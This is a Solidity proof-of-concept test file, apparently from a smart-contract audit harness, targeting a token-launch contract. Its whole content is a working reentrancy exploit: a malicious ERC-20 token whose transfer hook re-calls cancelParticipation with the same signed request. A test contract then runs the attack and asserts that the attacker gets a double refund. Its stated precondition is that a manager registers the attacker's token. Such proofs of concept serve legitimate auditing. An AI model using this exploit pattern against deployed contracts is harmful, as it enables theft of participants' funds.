// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract MaliciousToken_441_L01_r1 {
    string public name = "Evil";
    string public symbol = "EVL";
    uint8 public decimals = 18;
    uint256 public totalSupply;
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;

    Launch public launch;
    CancelParticipationRequest public req;
    bytes public sig;
    bool public armed;

    function setReentry(Launch l, CancelParticipationRequest calldata r, bytes calldata s) external {
        launch = l;
        req = r;
        sig = s;
        armed = true;
    }

    function mint(address to, uint256 amt) external {
        balanceOf[to] += amt;
        totalSupply += amt;
    }

    function approve(address sp, uint256 amt) external returns (bool) {
        allowance[msg.sender][sp] = amt;
        return true;
    }

    function transfer(address to, uint256 amt) external returns (bool) {
        return _move(msg.sender, to, amt);
    }

    function transferFrom(address from, address to, uint256 amt) external returns (bool) {
        uint256 a = allowance[from][msg.sender];
        require(a >= amt, "allowance");
        if (a != type(uint256).max) allowance[from][msg.sender] = a - amt;
        return _move(from, to, amt);
    }

    function _move(address from, address to, uint256 amt) internal returns (bool) {
        require(balanceOf[from] >= amt, "balance");
        balanceOf[from] -= amt;
        balanceOf[to] += amt;
        if (armed && to == address(this) && from == address(launch)) {
            armed = false;
            // reentrant cancelParticipation with same id + signature
            try launch.cancelParticipation(req, sig) {} catch {}
        }
        return true;
    }
}

contract Exploit_441_L01_r1 is ExhibitHarness {
    MaliciousToken_441_L01_r1 evil;
    address attacker = address(0xBAD);

    function _setupEvilGroup() internal {
        evil = new MaliciousToken_441_L01_r1();
        evil.mint(attacker, 10_000e18);
        CurrencyConfig memory cfg = CurrencyConfig({tokenPriceBps: 1e18, isEnabled: true});
        LaunchGroupSettings memory s = LaunchGroupSettings({
            startsAt: block.timestamp,
            endsAt: block.timestamp + 1 days,
            minTokenAmountPerUser: 500e18,
            maxTokenAmountPerUser: 3000e18,
            maxTokenAllocation: 10_000e18,
            finalizesAtParticipation: false,
            status: LaunchGroupStatus.ACTIVE
        });
        vm.prank(manager);
        launch.createLaunchGroup("evilgroup", address(evil), cfg, s);
    }

    function _attackerParticipate() internal returns (CancelParticipationRequest memory r, bytes memory s) {
        ParticipationRequest memory p = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: "evilgroup",
            launchParticipationId: "evilpart",
            userId: "eviluser",
            userAddress: attacker,
            tokenAmount: 1000e18,
            currency: address(evil),
            requestExpiresAt: block.timestamp + 1 hours
        });
        s = _signRequest(abi.encode(p));
        vm.startPrank(attacker);
        evil.approve(address(launch), 1000e18);
        launch.participate(p, s);
        r = CancelParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: "evilgroup",
            launchParticipationId: "evilpart",
            userId: "eviluser",
            userAddress: attacker,
            requestExpiresAt: block.timestamp + 1 hours
        });
        s = _signRequest(abi.encode(r));
        evil.setReentry(launch, r, s);
        vm.stopPrank();
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1); // manager must register the attacker's token as currency

        _setupEvilGroup();
        (CancelParticipationRequest memory r, bytes memory s) = _attackerParticipate();

        _attacker(attacker);
        _protocol(address(launch));
        _measureToken(address(evil));

        uint256 before = evil.balanceOf(attacker);

        vm.prank(attacker);
        launch.cancelParticipation(r, s);

        uint256 afterBal = evil.balanceOf(attacker);
        // double refund: attacker should gain an extra 1000e18 beyond getting its stake back
        assertGt(afterBal, before, "no reentrant double refund");
    }
}
```